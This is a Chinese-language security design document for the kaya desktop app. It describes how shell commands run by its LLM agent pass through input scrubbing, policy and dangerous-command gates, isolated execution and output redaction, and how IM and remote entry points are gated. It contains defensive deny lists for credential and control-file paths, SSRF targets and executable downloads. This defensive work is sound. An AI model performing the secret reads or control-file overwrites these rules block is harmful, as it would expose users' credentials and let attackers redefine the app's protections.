Linux保持大小写敏感。应用代理不改变safety/scrub规则与deny前缀。

---

## 3. 5 道关卡:scrub 是兜底,policy + safety 是主防

下列检查适用于受限工具。普通桌面 Chat 按第 1 节的工作区权限读写文件。工具输出可能包含文件内容，模式匹配脱敏可能遗漏敏感信息。

```
   用户输入 (你打字 / 粘贴的内容)
       │
       ▼
   ┌──────────────────────────────────────────┐
   │  第零关 · 用户输入 guard                  │
   │  位置: 前端 runAgent 入口 + Rust llm_chat │
   │  动作: scrub-first → truncate 32 KiB      │
   │  失败模式: scrub regex 漏判                │
   │  兜底: 「已脱敏」badge 提示                 │
   └──────────────────────────────────────────┘
       │
       ▼  (scrubbed text 已是 redact 后内容)
   ┌──────────────────────────────────────────┐
   │  第一关 · Policy gate (能力策略)           │
   │  位置: Rust run_shell stage 1            │
   │  动作: 黑名单/白名单 + 管道分段 + trusted  │
   │         read (cat ~/.kaya/*              │
   │         / head / tail / grep /           │
   │         sed -n 等)+ trusted download     │
   │         (curl -o ~/.kaya/                │
   │         <安全后缀> URL)                   │
   │         + redirect 门控(> / >> 仅当目标  │
   │         在 ~/.kaya/ 内且扩展名安全时放行, │
   │         round-68)                        │
   │  失败模式: 新加的"危险命令"没被覆盖         │
   │  兜底: 默认拒绝,LLM 收到结构化错误          │
   └──────────────────────────────────────────┘
       │
       ▼
   ┌──────────────────────────────────────────┐
   │  第二关 · Safety gate (危险命令检测)       │
   │  位置: Rust run_shell stage 2            │
   │  动作: DANGEROUS/REPL/OPERATION 正则      │
   │  失败模式: heredoc / $(...) / `...` 嵌套   │
   │  兜底: 递归扫描 depth=3 + base 正则        │
   └──────────────────────────────────────────┘
       │
       ▼  (通过的命令)
   ┌──────────────────────────────────────────┐
   │  第三关 · Execute 隔离                      │
   │  位置: Rust run_shell stage 3            │
   │  动作: zsh -f -c <cmd> (不读 .zshrc)       │
   │  设计: 与用户 PTY 完全独立                  │
   │  限制: 默认 8s 超时(用户可配,du/find/ │
   │         grep 等慢扫描命令下限 30s)+     │
   │         100KB 输出上限                  │
   └──────────────────────────────────────────┘
       │
       ▼  (执行产出)
   ┌──────────────────────────────────────────┐
   │  第四关 · Output scrub (凭据脱敏)          │
   │  位置: Rust run_shell stage 4            │
   │  动作: ~38 类 secret/PII 正则,整块 PEM    │
   │  失败模式: 多层嵌套编码(单层 base64/    │
   │         hex 已由 §7.9 重扫层覆盖)         │
   │  兜底: 用户主动开 trusted read 时仍会 scrub │
   └──────────────────────────────────────────┘
       │
       ▼  (scrubbed output)
   进 LLM context
```

**用户在 terminal 里敲的命令不经过任何门** — 那是你的 shell,你的责任。

---

## 4. 第零关:用户输入 Guard

跑在**两处** — 前端 `runAgent` 入口 + Rust `llm_chat` 入口。两次跑同一
个 pipeline,**任何一头失败都不让 raw text 出门**。

### 4.1 顺序关键:先 scrub,再 truncate

如果先 truncate 再 scrub,secret 可能**正好骑在截断边界**上,被切一
半泄漏给 LLM — 截断后的前半段就是真实 secret 的前缀。scrub-first
保证:任何被 redact 的 span 要么完整保留 (`[REDACTED:private-key]`),
要么完全消失,不会切一半。

实现:

- 前端: `src/lib/userInputGuard.ts::applyUserInputGuard`
- Rust: `crates/kaya-core/src/llm/user_input_guard.rs::apply_user_input_guard`
- CLI: `crates/kaya-cli/src/input_guard.rs::guard`

### 4.2 32 KiB 硬上限

`USER_INPUT_MAX_BYTES = 32768`(v1.2.3: 4096 → 65536 → 32768),前端和 Rust 各自
一个常量,锁在 cargo tripwire + vitest test 里。截断按 UTF-8 码点二分,
emoji / surrogate pair 不切一半。

### 4.2.1 粘贴图片不进文本 guard(2026-10-02)

粘贴图片的 base64 数据**不经过本节的用户输入 guard**:它走 `llm_chat` 的
`ChatArgs.images` 独立 wire 字段(与 `agent_target` 前缀在 scrub 后拼接同一
先例),不占 32 KiB 文本预算。base64 图片数据在形态上与高熵 secret 不可
区分,进 guard 会被误 redact 再截断,反而破坏图片;真正的防线在 Rust 入口
的 `validate_images`(`src-tauri/src/llm_commands.rs`)——逐张复验张数 ≤4、
解码后 ≤5MB、mime ∈ {png, jpeg, webp, gif}(SVG 拒绝:多数端点不支持且可
携带脚本),超限返回 `images_invalid:` sentinel,前端映射为友好提示。图片的
隐私边界由「发送对象 = 当前选用的模型」保证(见 §2),不由文本 scrub 保证。

### 4.3 全 PEM 整块 redact(2026-06-19 事故)

> 事故复盘:一个用户粘贴了完整 RSA 私钥,旧 regex 只匹配
> `-----BEGIN ... PRIVATE KEY-----` 标记行,**整段 base64 body 直接
> 走 LLM**,在 chat UI 上明文显示。

修复后,`-----BEGIN ... PRIVATE KEY-----` + body + `-----END ... PRIVATE
KEY-----` 整块匹配(非贪婪 body),整段密钥作为一整块
`[REDACTED:private-key]`。支持 PKCS#8 unencrypted / RSA / OPENSSH /
DSA / EC / ENCRYPTED / PGP 7 种类型变体。Rust 端 regex 不支持
backreference,所以枚举了 7 个 BEGIN/END 对作为 alternation。Type
alternation 是**可选**的 — 抓 PKCS#8 (`-----BEGIN PRIVATE KEY-----`)
这种没 type 前缀的。

Rust 和 TS 端共享同一份正则的访问入口(`crates/kaya-core/src/llm/
scrub.rs::ssh_key_regex()`),避免两边漂移。

### 4.4 `originalBytes` 反映原始输入

UI 提示"原 5.0 KiB → 4.0 KiB"必须用**原始**输入字节数,不能用
post-scrub 字节数 — 一次 scrub 可能把 5 KiB 的粘贴缩到 1 KiB
(PEM body 占了 4 KiB),用户看到 "原 1 KiB" 会以为"我就打了 1 KiB"。
回归测试 `userInputGuard.test.ts::originalBytes reflects RAW input bytes`
锁这条不变量。

### 4.5 命中时 UI 显式提示

用户消息命中 redaction 时,UI 渲染「已脱敏」badge;截断时显示"已截断:
原 N KiB → M KiB"。**用户清楚知道发生了什么**,而不是"系统默默改了我的话"。

### 4.6 IM channel 入口(2026-08-22,v2.1.0;2026-09-20 接入 Slack)

飞书 / 企业微信 / Slack(2026-09-20)是 chat 输入框之外的**第二个用户输入入口**:允许名单里的
用户在 IM 里给机器人发消息,由本机 kaya 的 LLM 处理并流式回复。入口换了,
防线不换 —— 每条 inbound 消息走的仍是**同一条五道关卡 pipeline**:

- **第零关照跑**:消息在进 agent loop 前过同一份 `user_input_guard`
  (scrub-first → truncate 32 KiB);工具调用照常经 policy → safety →
  隔离执行(`zsh -f -c` 独立子进程)→ output scrub。对话使用 Composer 中选定的
  kaya 对话模型与本机统一模型网关路径(§7.11):BYOK 经本机网关脱敏后转至所选 provider(未走网关 fail-closed 拒发),内置模型经网关走
  已声明的 yunhou `/chat` 代理,不会因入口整理改变出口。
  隔离执行的子进程环境与桌面同源 —— boot 捕获 + 逐值 Strict scrub 的
  env 快照(§6),2026-09-07 起 IM 与桌面共享**同一份**(此前 IM 侧是
  空快照,子进程只继承 kaya 父进程 env);子进程可见环境由此与桌面完全
  同级,属「IM == 桌面 chat」契约内的刻意对齐。
- **准入 allowlist(默认拒绝陌生人)**:按平台用户标识准入 —— 飞书填
  open_id(`ou_` 开头),企业微信填成员 userid,Slack 填 member ID
  (`U` 开头,2026-09-20)。不在名单里的用户消息
  **直接丢弃**,不进 LLM、不产生回合、不留 conversation。名单为空时
  渠道无法启动 —— 没有准入限制等于任何人都能让 LLM 在本机执行命令。
- **coding 能力受同一套总闸 + 授权闸约束**(2026-08-22 镜像对齐):
  IM turn 的工具表与桌面全集对齐,但 `terminal_write` 仅当 coding
  模式总闸快照开启时才注册,且执行前仍逐 tab 检查授权表 + 每分钟写
  预算(与桌面同一检查点);`agent_config` 的 edit 仍走共享授权闸,
  未授权只发授权请求、不写盘。飞书 / Slack 侧授权决议经**交互卡片(按钮)**做出
  (2026-08-22 P2 / 2026-09-20,见 §4.7);企微侧本轮无卡片,决议仍在桌面端做出,
  IM 侧无法自我授权。
- **凭证只存 macOS Keychain**:飞书 App Secret / 企微 Secret / Slack 双 token(app-level `xapp-` + bot `xoxb-`,2026-09-20)在保存时写入
  系统钥匙串,不落盘文件、UI 不回读显示,也绝不随对话内容发往任何 LLM provider。
- **长连接直连平台**:飞书走官方 WebSocket 长连接(open-lark),企微走
  `wss://openws`,Slack 走 Socket Mode WSS(app-level token 换 `connections.open`
  拿 URL,2026-09-20),**不需要公网 IP 或回调服务器**,也没有第三方中转;
  `~/.kaya/channels/sessions.json` 只保存会话映射。恢复镜像目标需要匹配账号、部署、渠道、应用、机器人凭据和准入名单。没有可信记录时，等待下一条通过准入的消息。IM 会话复用既有的
  conversation JSONL 落盘(`~/.kaya/conversations`,见 §8)。**如实说明**:
  channel 入口暂未接入审计 JSONL —— audit trail 里没有 IM 收发行,
  该缺口计划后续 round 补齐;五道关卡本身不依赖审计日志,在 IM 管线内
  照常逐关执行。

### 4.7 IM 渠道与镜像(2026-08-22)

镜像是 §4.6 之上的**可选增强**,把「对话内容出本机」的边界从 LLM
provider 一条路径扩到两条,因此全部默认关、显式 opt-in:

- **镜像 = 全项目唯一的内容出本机新增路径,默认关**。开启前,出本机的
  对话内容只发往生效的 LLM provider;开启「桌面 → IM 镜像」后,桌面
  chat 的消息流(含你的输入回显「你:…」)会实时推送到你指定的 IM 聊天。
  普通桌面消息提交后才复核镜像开关、原渠道实例与收件人，匹配才建卡和回显。
  启动失败或提交被明确拒绝时不建卡、不回显。
  开关在 Settings → IM 渠道,运行中可即时切换(`channel_set_mirror`),
  关镜像不断绑定 —— 重开时原 chat 继续镜像,不重复通知。
- **双向镜像共用同一条出站管线**:桌面 → IM 方向经 FanoutSink 复用
  ChannelEventSink(与 IM turn 同一渲染 / 节流 / 出站);IM → 桌面方向
  把 IM turn 的事件扇出到 WebView(与桌面 llm_chat 同一个 sink 实现)。
  内容在源回合已过 output scrub 第 4 关(桌面回合按用户设置档位,
  IM 回合固定 `ScrubLevel::Strict`),镜像出站管线本身不再重复 scrub。
- 模型历史按实际运行时、路由和入口绑定。镜像共用显示会话及事件，
  工具步骤和下次发起模型请求均只读对应历史。无路由证据的旧消息可在会话中查看。
- **飞书 / Slack 授权卡片等效桌面授权卡**(2026-08-22 P2;Slack 2026-09-20
  接入,Block Kit 交互按钮):terminal_write /
  agent_config edit 的授权请求在飞书 / Slack 渲染成带「批准 / 拒绝」按钮的交互
  卡片,决议写入**与桌面共享的同一份 grant store** —— IM 批的桌面认,
  桌面批的 IM 认,不存在第二套授权状态。安全边界:操作者必须逐字在
  准入 allowlist(与入站消息同一道闸,陌生人回调静默丢弃);按钮指纹
  由本机组装、回调解析失败一律 fail closed;决议留痕 app_log,操作者
  只记长度不记内容。卡片 detail 的目标展示名是组合可辨识标签(运行
  实例 ID + 项目标签 / cwd 尾段,2026-10-01 起;cwd 基名属进程元数据,
  与通知摘要同口径),标题 / 路径分量出站前经控制字符与 markdown
  元字符清洗,指纹仍用裸 paneId、与展示标签解耦。
- **agent 状态主动通知**(2026-08-22 P3):镜像开启时,绑定 tab 里的
  编程 agent 状态变化(等输入 / 空闲完成 / 上线 / 退出)主动推送到镜像
  聊天,按渠道语言快照出 zh/en。通知里的画面摘要(excerpt)与桌面
  「待决策条」用的是**同一段已过 scrub 的文本**(watcher emit 前过
  scrub_text 同一管道),不是新的内容出口;per (tab, kind) 冷却
  (60s / 300s / 30s)防通知风暴;推送全部失败静默,绝不影响 watcher
  与 IM 主链路。
- **IM 工具表已与桌面全集对齐**(2026-08-22 镜像对齐):terminal_read /
  terminal_write / agent_config / task_list 与桌面共享同一份 store
  (终端历史 / writer / grant / abort 表 / 任务清单快照)。`terminal_write`
  仍由 coding 模式总闸照管 —— **总闸是桌面与渠道共享的原子标志,桌面开关
  扳动经 `channel_set_coding_mode` 即时写入渠道侧,下一 IM turn 生效**;
  写入本身仍受逐 tab 驾驶授权约束。
- **如实说明(企微限制)**:企业微信的镜像回显(UserEcho)与主动通知
  依赖活跃的回调登记(纯桌面场景没有 IM turn 在途时,出站消息可能
  **静默丢失**);本轮仅飞书做了真机验证,企微镜像能力以代码对齐为准、
  未经真机验收。
- **受限回合的文件权限与 Codex 原生隔离边界**。IM 消息管线中的文件工具和桌面初始工具使用 `restrict_sensitive_reads`。受限读取拒绝 `~/.kaya/` 下的 `codex/`、`codex-runtime/`、`memory/`、`audit/`、`conversations/`、`channels/`、`remote/`、`debug/`、`tmp-images/` 等敏感目录。桌面宿主确认临时线程后移除 `run_shell` 和 `git_remote`，目录列表仍按实际路径检查。Apple Silicon 桌面 Chat 系统 Codex 主槽（`kaya:system-chat`）激活原生能力后按三级隔离运行：① **已绑定非保护 `project_root` 的普通持久可写回合**（`AskWorkspace` 默认 / `AutoWorkspace` / `FullAccess`）走 `NativeDirect`，经只读 APFS CoW 克隆与单遍 `ring` 硬件 SHA-256 密封暂存，子进程固定走本机 `kaya_gateway`（强制 CLI `-c` 覆盖、白名单 `child_env` 剥离上游密钥与代理、禁止写入 `auth.json` 与继承 `projects` 信任、固定 `approvals_reviewer = "user"`、按当前 `project_root` 重建 `[sandbox_workspace_write]` 且锁定 `exclude_slash_tmp = true` / `exclude_tmpdir_env_var = true` / `network_access = false`，握手及热复用前均经 `config/read(cwd)` 复验）；仅在用户显式开启 `codex_allow_external_ecosystem`（默认 `false`）且非只读时加载 `~/.codex/config.toml` 的 `mcp_servers`/`plugins`/`marketplaces`，`~/.codex/skills` 仅在非符号链接且规范化位于用户主目录内时经 `skills/extraRoots/set` 挂载；② **`ReadOnly` 档位或未绑定项目（`project_root == None`）的主槽回合**统一强制走 `ReadOnlySeatbelt`（零 MCP/插件、零 `remote_bridge`、禁用外部生态、仅开放受限只读宿主工具含 `list_dir`，禁止写入与审批提权，从预热或可写档位切入只读强制重建进程）；③ **临时隔离回合**（图片 / Coding 只读汇报 / 监督上下文 / 切换交接摘要 / 活跃本机 AGY）隔离至独立临时槽位 `kaya:system-chat-temp` 并保持 `TemporarySeatbelt`（`native_protocol = false`、空闲 8 分钟回收），避免驱逐常驻主槽。5 类原生交互审批/提问仅允许服务端核验的 `"main"` 窗口交互式桌面回合响应，会话级授权后切档强制重建 sidecar；系统 Codex 升级期间在途回合继续使用只读克隆零中断，空闲 60 秒巡检或 Agent Hub 变更即时触发优雅热替换与后台零 LLM 预热。跨机协同 v2 远端节点不运行模型，也不提供通用文件读取。云端用量上传的**本机状态**
  (`~/.kaya/usage/upload-<部署>.json` 及其原子写临时文件
  `usage/upload-<部署>.json.tmp`,含 account_id / device_id / 供应商维度映射;
  **2026-10-30 起按部署分** —— cn / intl 两套独立的云端与账号各持一份,
  旧版共享的 `usage/upload.json` 只作一次性迁移源)
  同样 `[policy:trusted-read-miss]` 拒(IM 渠道回合不得读走);**`usage/`
  子树按「只放行用量事件文件」逐路径判定** —— 目录本体(显式路径
  `grep -r x ~/.kaya/usage` 的递归读、cwd = 该目录的裸递归搜索)、
  状态文件、原子写临时文件、跨进程锁文件、以及会匹配到它们的通配形态
  (`~/.kaya/usage/*` / `upload.json*` / `upload-*.json*`)一律拒(词法层无法展开通配符,
  只禁精确路径挡不住);**用量事件文件**
  (`usage/events-YYYY-MM-DD.jsonl`,只含计数与 provider / model 标识)
  照常可读。受限入口禁止读取共享 Codex 目录、审计和会话原文，目录列表还会核验解析符号链接后的实际路径。IM 仅接收白名单用户输入，不能借此管理定时任务、创建任务或操作跨 Agent 任务队列。

### 4.8 远程访问(relay 中转)(2026-09-15,Phase 1)

远程访问(设置 → 远程访问)是 chat 输入框与 IM 渠道之外的**第三个用户
输入入口**,也是继 IM 镜像之后第二条「对话内容出本机」的路径 —— 与
镜像同一定位:**默认关、显式 opt-in**,启用开关旁的文案明示中转口径
(「对话内容将经 yunhou 服务器中转,仅内存透传、不落盘」)。

- **relay 服务端口径(可由代码审验)**:仅内存路由 —— 不解析 payload、
  不持久化任何帧、访问日志不含 payload 与 user_text;全程 WSS(TLS);
  房间按 user_id 硬隔离(你的设备只有你自己账号下的浏览器端能连);
  relay ticket 由 access_token 经 `POST /relay/ticket` 换发,**5 分钟
  短期化**(续期即付费复查,付费丢失 ≤6 分钟收敛断连)。即使 relay
  被攻破,攻击者看到的也只是 TLS 之内、内存之中的实时流,无历史数据
  可拖库(与 /chat 代理同口径:服务端能看到转发内容,但不落盘)。
  **API 密钥不经中转。** 桌面端通过本机模型网关发起远程回合的模型请求，网关将
  系统钥匙串中的 BYOK 密钥仅用于供应商鉴权头。网关在实际出站及每次重放前复核
  会话状态、回合停止信号、路由和凭据。
- **五道关卡同构**:远程发起的消息走与桌面 / IM **同一条管线** ——
  `channels::handle_inbound` 入口 → 同一份 `user_input_guard`
  (scrub-first → truncate 32 KiB)→ 工具调用照常 policy → safety →
  隔离执行(`zsh -f -c` 独立子进程)→ output scrub。scrub 档位取
  桌面 Normal 档(Balanced)—— 远程操作者是机主本人,而非 IM 的
  Strict 档(面向名单里的 IM 消息发送者)。
- **授权状态唯一**:远程端可对 terminal_write / agent_config edit 的
  授权请求做批准 / 拒绝,决议写入**与桌面共享的同一份 grant store** ——
  远程批的桌面认,桌面批的远程认,不存在第二套授权状态(与飞书授权
  卡片同构);terminal_write 仍受 coding 模式总闸 + 逐 tab 授权 +
  每分钟写预算约束(与桌面同一检查点)。
- **付费硬门双侧一致**:kaya 侧 `remote_enable` 挂
  `require_paid_access("remote")`,relay 的 `/relay/ticket` 签发侧
  同挂 entitlement —— 不存在「relay 拒了但 kaya 显示已启用」的假态;
  `remote_disable` **永远放行**(fail-safe,降级 / 未登录也能关掉,
  不留「开着但关不掉」的卡死态)。
- **本地落盘**:设备身份(随机 ULID + 展示名)与 enabled 持久化开关落
  Apple Silicon Mac 上的 `~/.kaya-host/remote-access/device.json`（其他平台为 `~/.kaya/remote/device.json`）(0o600 原子写);设备名只用于远程端
  展示。relay ticket 与 access_token 不落盘(access_token 仅内存,
  refresh_token 在 macOS Keychain)。
- **如实说明(审计缺口)**:远程会话复用 IM 的 `handle_inbound` 管线,
  在途回合来源标记同样记为 `TurnOrigin::Im`(尚无独立 Remote 变体);
  与 §4.6 的 IM 渠道同口径 —— 远程收发行暂未接入审计 JSONL,该缺口
  计划后续 Phase 补齐;五道关卡本身不依赖审计日志,在远程管线内照常
  逐关执行。

### 4.9 跨机协同（单脑 + 远程节点 v2，2026-11-30）

跨机协同（设置 → 跨机协同）采用**单脑 + 轻量远程节点（Single-Brain + Remote Node `v2`）**架构：用户在桌面端或 IM 渠道操作的本机 Kaya 是唯一大脑；同一账号下的其他在线桌面设备作为受控的轻量观测/执行扩展节点，**不运行 LLM、不建跨机会话、不回显对端聊天记录、也不依赖对端 Chat 模型配置**。传输复用云中继通道（按需连接条件：`spa_enabled || peers.enabled`，且受 `require_paid_access("remote")` 门禁保护；登出或切换账号立即同步停止并清空跨机内存状态）—— relay 仍作为哑管道：不解析 payload、不持久化帧、访问日志不含正文；peer 帧使用强类型 `"kind":"peer"`、`v: 2` 信封（`PeerEnvelopeV2`），与 `RemoteInbound`（SPA）完全隔离，无 `v1` 向后兼容（`v != 2` 的设备直接标为版本不兼容并引导升级，不解析载荷）。**传输信任边界声明**：`v2` 当前依赖 WSS（TLS）传输加密、账号登录认证与 relay 服务端发送者身份盖章（`from_device_id` / `from_client_id` 由服务端覆写），**暂不提供设备级端到端加密（E2EE）或端到端密码学帧签名**（`PeerEnvelopeV2` 的 `sig` / `enc` 字段当前保留为空 `None`）。

- Apple Silicon Mac 上设备身份、浏览器远程开关、跨机授权、锁和撤权计数同存于宿主目录。首次升级生成新设备身份，远程访问默认关闭。旧文件保留，需重新启用远程访问并重新授权设备和项目。目录重定向、文件硬链接或无法验证时拒绝使用。
- 设备身份变更时，原本机未结工作标为待核对。即使已认领，设备身份再次变更后仍须重新核对，保留首次换代前的执行来源和投递状态。认领仅变更工作记录归属，记录只供观察，不重发指令、不迁移执行占用，也不恢复项目、Agent 或远程权限。跨机工作不能通过此入口认领。
- **默认关与未授权零出站广播**: Apple Silicon Mac 上的 `~/.kaya-host/remote-access/peers.json`（其他平台为 `~/.kaya/remote/peers.json`）（v2 schema，`fs2` 文件锁 + `O_NOFOLLOW` + `fchmod(0o600)` 原子写；损坏按默认关处理）的 `enabled` 总开关默认 `false`。`enabled == false` 或目标设备不在白名单（`mode == off`）时，节点**零出站 `AgentEvent`**（仅向同账号在线设备发送最小发现帧 `Hello`，包含结构化清洗后的 `device_name` 与 `protocol_v: 2`，**不再携带本机已安装 Agent 清单**），且拒绝一切 `ReadRequest` / `WriteRequest`（直接返回 `AccessDenied`；metadata-only 跨机帧诊断需通过 `KAYA_PEER_DIAG=1` 显式开启并写入 tag=`peer` 的 app_log，此外仅在出站发送受阻时记录节流的 metadata-only `peer_send_failed` 告警）。只有在 `enabled == true` 且目标设备获授权时，才向该设备**定向推送**圈定范围内的非 AGY `AgentEvent`（严禁全房广播）。
- **两级有效权限与本机 Agent 圈定**: 每台同账号设备的授权在设置页按三态配置：`off`（不允许）/ `observe`（仅观测）/ `control`（观测 + 操控），并按**B 端本机**非 AGY 协作 Agent 清单圈定范围（空数组 = B 端所有非 AGY 白名单协作 Agent；`antigravity-cli` 在保存与加载双端强制剔除/拒收）。旧 `peers.json`（v1）迁移遵循零提权原则：原 `allow_host_chat = true` 仅迁为 `observe`，旧 `auto_grant` 字段直接丢弃。权限降级或缩小圈定时，B 端立即撤销对应内存授权并主动推送 `Exited` 摘除对端投影。
- **`observe` 与 `control` 边界（与 B 端 `coding_mode` 解耦）**:
  - `observe`：仅推送圈定 Agent 的 `AgentEvent` 摘要并响应 `ReadRequest`（`Screen` / `Report` / `StateSnapshot`）；拒绝一切 `WriteRequest`（含菜单应答与终端写入）。
  - `control`：在 `observe` 基础上允许响应 `WriteRequest::Input` 与显式点击的 `WriteRequest::MenuAnswer`（仅 `'1'..='9'` + 当前 `generation` + 一次性 `waiting_token`；在 `PaneWriteDomain` 与 `writer.lock()` 内完成前向复验，仅在紧邻 `write_all` 前原子消费票据）。B 端是否接受跨机操控仅由 `peers.json`（总开关 + `control` + 本机 Agent 圈定）与运行时逐实例授权决定，不要求 B 端额外打开主聊天面板的 `coding_mode`；B 端本机 `automation-scopes` 暂停围栏与前台双采样仍 100% 生效。
- **内存逐实例授权不改盘**: B 端 `RemoteGrantStore` 严格按强类型四元组 `(source_device_id, pane_id, agent_id, generation)` 在**纯内存**登记运行时写入授权，tab 关闭、Agent 退出/换代（`generation` 变化）、对端离线或 `peers.json` 降级即刻失效。`WriteRequest::Input` 未获授权时返回 `NeedGrant`，在 A/B 两端桌面及飞书互动卡呈现带设备名的单次授权卡，经 `GrantSync` 双向同步决议与消解。`GrantSync` 协议结构上**不含 `remember_scope`**，严禁 A 端任何操作远程改写 B 端磁盘上的 `peers.json`。
- **跨机 / IM / Remote SPA 对 AGY 全链路绝对排除**: `antigravity-cli`（AGY）被排除在所有跨机 `AgentEvent` 出站、`ReadRequest` / `WriteRequest` 受理、`RemoteAgentRegistry` 投影、`peers.json` 圈定清单以及跨机 / IM / Remote SPA 的 `agent_situation` / `terminal_read` / `agent_state` / `agent_report` 之外（`native_tab_fg_agy_probe` 对无有效 `shell_pid` 的真实 PTY 及存活真实 PTY 的 `Indeterminate` 前景探测均 fail-closed，`terminal_list_probe` 遇单节点 `started == 0` / 元数据缺失仍完成剩余有界祖先链或子树遍历），全链路零投影、零读取、零写入；仅未扇出到 IM 镜像或 Remote SPA 的纯本机桌面聊天（含 Codex 主聊天与桌面隔离 AGY Coding 只读汇报）可只读感知本机已核验活跃 AGY 的状态与终端输出，且始终无写入权；桌面本机 AGY 只读态势仅作为当回合临时前缀注入桌面 LLM 请求（不进入共享 `ConversationStore` / `list_meta`、不随 `UserMessageCommitted` 扇出到 IM 镜像或 Remote SPA），普通桌面回合挂接 IM 镜像或 Remote SPA 时禁用本机 AGY 态势与工具（`allow_local_agy = false`），涉及本机 AGY 的 Coding 只读汇报仅在桌面运行（不挂接 IM 镜像与 Remote SPA sink、不落共享 `ConversationStore`），所有复用共享 `ConversationStore` 的非 AGY 只读汇报一律固定 `allow_local_agy = false`；Remote SPA 的 `AuditSessionsSource::read_session` 在返回前过滤本机 AGY 汇报与触及本机 AGY 工具的审计事件（本地桌面 `audit::io::read_session_in` 保持完整可见）。
- **隐私脱敏、体积上限与跨代日志基线隔离**:
  - 离开本机的自由文本（屏尾、滚动日志报告、摘录、菜单标签、状态栏、`cwd`、`project`、写入预览）在 B 端先行还原行覆写（`clean_terminal_text`），再执行 `ScrubLevel::Balanced`（当发起端明确指定 `strict_scrub = true` 如 Coding Mode 只读汇报时，B 端出口即执行 `ScrubLevel::Strict`，A 端入口二次 `Strict`），并做 UTF-8 char-boundary 有界截断，保证附加截断提示后的总字节数严格 `Screen <= 8 KiB`、`Report <= 64 KiB`（默认 32 KiB）。
  - `Hello` 解码时拒绝原始设备名超过 128 个 Unicode 码点或含控制字符、行分隔符的帧。`Presence` 的无效名称回落 `device_id`。桌面名称剔除包括 ALM（U+061C）在内的不可见双向、零宽格式字符，清洗后为空时回落 `device_id`。模型态势和工具输出按本轮脱敏档位清洗设备名，飞书授权卡使用 `Strict`。这些出口先脱敏，再限制名称长度。Coding 自动汇报的自由文本字段同样先脱敏再裁剪。
  - **跨代滚动日志基线隔离**。`SCROLLBACK_FILES` 维护每 tab 单调累计写入字节偏移（日志 10 MiB 轮转重写时按单调偏移换算）。活 PTY 需要内核读缓冲排空证明才能为 `(pane_id, generation)` 建立基线。远程 `ReadRequest(Report)` 仅返回基线之后的新增字节。无法证明缓冲已排空（含当前 Windows ConPTY）或基线之后尚无新增日志时，提示改用实时 `terminal_read`。
  - **账号边界**。登出或切换账号会清除桌面的发现设备缓存，包括离线标签和远程 Agent 摘要，并按投影水位丢弃迟到的旧投影帧。
- **`RemoteInbound` 单跳与安全加固**:
  - Relay 服务端继续覆写 `from_device_id` / `from_client_id`。`PeerPump` 正面要求 `from_device_id.is_some() && from_client_id.is_none()` 且非本机；`RemoteInbound`（SPA，仅在 `spa_enabled == true` 时挂载）正面要求 `from_client_id.is_some() && from_device_id.is_none()`，并对所有入站命令的 `conversation_id` 强制执行 `validate_session_id` 校验防止路径穿越，同时显式注入 `remote_bridge: None` 保持 SPA 单跳（不做 A→B 两跳代理）。
  - Apple Silicon Mac 上的 `~/.kaya-host/remote-access/device.json`（其他平台为 `~/.kaya/remote/device.json`） 读写受跨进程文件锁保护，损坏时返回明确错误、绝不静默重铸新 ULID。诊断与告警日志严格 metadata-only（设备 ID、帧类、请求 ID、固定错误码），零正文、零凭据。

---

## 5. 第一关 + 第二关:Policy + Safety Gate

LLM 调 `run_shell` 走 Rust 端 4 阶段 pipeline 的前两阶段:

### 5.1 Policy(能力策略,3 语义表 + 7 个 deny 类别)

源码: `crates/kaya-core/src/llm/policy.rs`(308 个 cargo test,2026-10-15 发版重测)。round-67(2026-07-05)起,能力策略**不再是黑/白名单二元结构**,而是 **3 个语义表(METADATA / STREAM_TRANSFORMERS / FILE_READERS)+ 永久 blacklist + allowlist-miss 兜底**,deny reason 带结构化前缀 `[stage:subcategory]`(详见 §5.1.1)。系统 prompt(`policy_prompt::render_allowed_section_*`)与 run_shell 工具描述(`tools/run_shell.rs::rules_prose`)从同一份数据源生成,单一真相,无法漂移。

- **trusted_download 子阶段(round-57, 2026-06-28)**:LLM 可以用
  `curl -o ~/.kaya/<file> URL` 把外部上下文下载到 trusted
  root。`-o` / `--output` / shell-redirect `>` 解析 write target,后缀
  过安全检查(.sh / .py / .exe / .dmg / 等被拒,见
  `BLOCKED_DOWNLOAD_EXTS`);URL 必须 http(s) 且不指向
  loopback / link-local / cloud-metadata(SSRF)。**v2.1.10 review
  M-sec-1 收紧**:trusted download 拒收 `-L` / `--location` ——
  跟随 302 重定向会绕过首跳 URL 校验(重定向目标可指向任意
  主机);想跟重定向就再发起一跳,每跳都过 URL 校验。**新隐私面**:
  下载的字节本身不直接进
  LLM —— 只有 LLM 后续 `cat` 才会通过 trusted_read 读回;文件落在
  用户可见路径,可由用户随时检查 / 删除。**2026-10-04 review M4
  收紧**:root 内 + 安全扩展名还不够 —— 写入目标落在**控制面相对
  路径**(`agent-overrides.json` / `model-library.json` /
  `version.json` 与 `agents.d/` / `agent-runtimes/` / `channels/` / `remote/` /
  `conversations/` / `audit/` / `memory/` / `docs/` / `terminal/` /
  `history/` / `logs/` / `debug/` / `tmp-images/` 子树)一律拒
  (`[policy:trusted-download-miss]`,下载内容与 shell 重定向同一
  口径):这些文件定义 kaya 自身的行为与安全语义(agent 识别白名单、
  模型绑定、通道会话、注入 system prompt 的本地文档、审计/记忆/会话
  取证),被公网 payload 覆写等于攻击者重新定义防护语义。读取仍须通过敏感路径检查。
  词法检查本身不能证明链接的实际目标。IM 与远程 `run_shell` 只接受裸命令名，
  受检路径在主目录展开后仍含 `$` 则拒绝，Unix 下拒绝反斜杠转义。macOS 在受限命令
  执行时由 Seatbelt 禁止跟随可信根内的符号链接（含目录和写入重定向），并单独禁止
  访问可信根下的 `terminal` 及其点后缀备份，不回退到无沙箱执行。其他平台没有此层保护。
  受限元数据查询在检查凭证目录时，缺少主目录或无法归一路径均拒绝，不按安全路径放行。
  普通桌面工作区禁止创建硬链接。其执行记录单独标记，不用受限命令白名单
  推断工作区沙箱在当时的授权和文件状态。详见
  [`docs/superpowers/specs/2026-06-28-trusted-download-design.md`](./superpowers/specs/2026-06-28-trusted-download-design.md)。

  > Windows:PowerShell 里 `curl` 是 Invoke-WebRequest 别名,trusted download 教/用 `curl.exe` 显式形态(`table_base_key` 剥 `.exe` 归一后同样命中 `curl` 白名单条目,2026-08-25 W2)。

